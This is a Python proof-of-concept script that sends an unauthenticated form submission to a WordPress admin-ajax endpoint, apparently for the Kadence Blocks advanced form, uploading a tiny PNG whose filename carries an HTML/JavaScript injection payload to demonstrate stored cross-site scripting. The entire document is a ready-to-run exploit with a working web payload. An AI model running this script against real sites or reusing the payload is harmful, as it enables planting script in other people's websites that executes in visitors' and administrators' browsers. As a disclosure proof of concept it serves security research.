import requests

url = "http://domain-wordpress/wp-admin/admin-ajax.php"

headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:150.0) Gecko/20100101 Firefox/150.0",
    "Referer": "http://domain-wordpress/test-xss-kadence/",
    "Origin": "http://domain-wordpress:8080"
}

cookies = {
    "mailpoet_subscriber": '{"subscriber_id":7}',
    "wordpress_test_cookie": "WP Cookie check"
}

data = {
    "field6f72d8-0a": "test@gmail.com",
    "fieldf960bf-00": "123",
    "_kb_adv_form_post_id": "360",
    "action": "kb_process_advanced_form_submit",
    "_kb_adv_form_id": "360-cpt-id",
    "_kb_form_verify": "62904619d1"
}

# minimal PNG bytes tạo trực tiếp trong code
png_bytes = (
    b'\x89PNG\r\n\x1a\n'
    b'\x00\x00\x00\rIHDR'
    b'\x00\x00\x00\x01\x00\x00\x00\x01'
    b'\x08\x02\x00\x00\x00'
    b'\x90wS\xde'
    b'\x00\x00\x00\x0cIDAT'
    b'\x08\xd7c\xf8\xff\xff?\x00\x05\xfe\x02\xfe'
    b'\xdc\xccY\xe7'
    b'\x00\x00\x00\x00IEND\xaeB`\x82'
)

files = {
    "field755777-f6": (
        "<img src=x onerror=alert(`unauth-stored-xss-as-${document.domain}`)>.png",      # filename custom tùy bạn sửa
        png_bytes,
        "image/png"
    )
}

r = requests.post(
    url,
    headers=headers,
    cookies=cookies,
    data=data,
    files=files
)

print(r.status_code)
print(r.text)
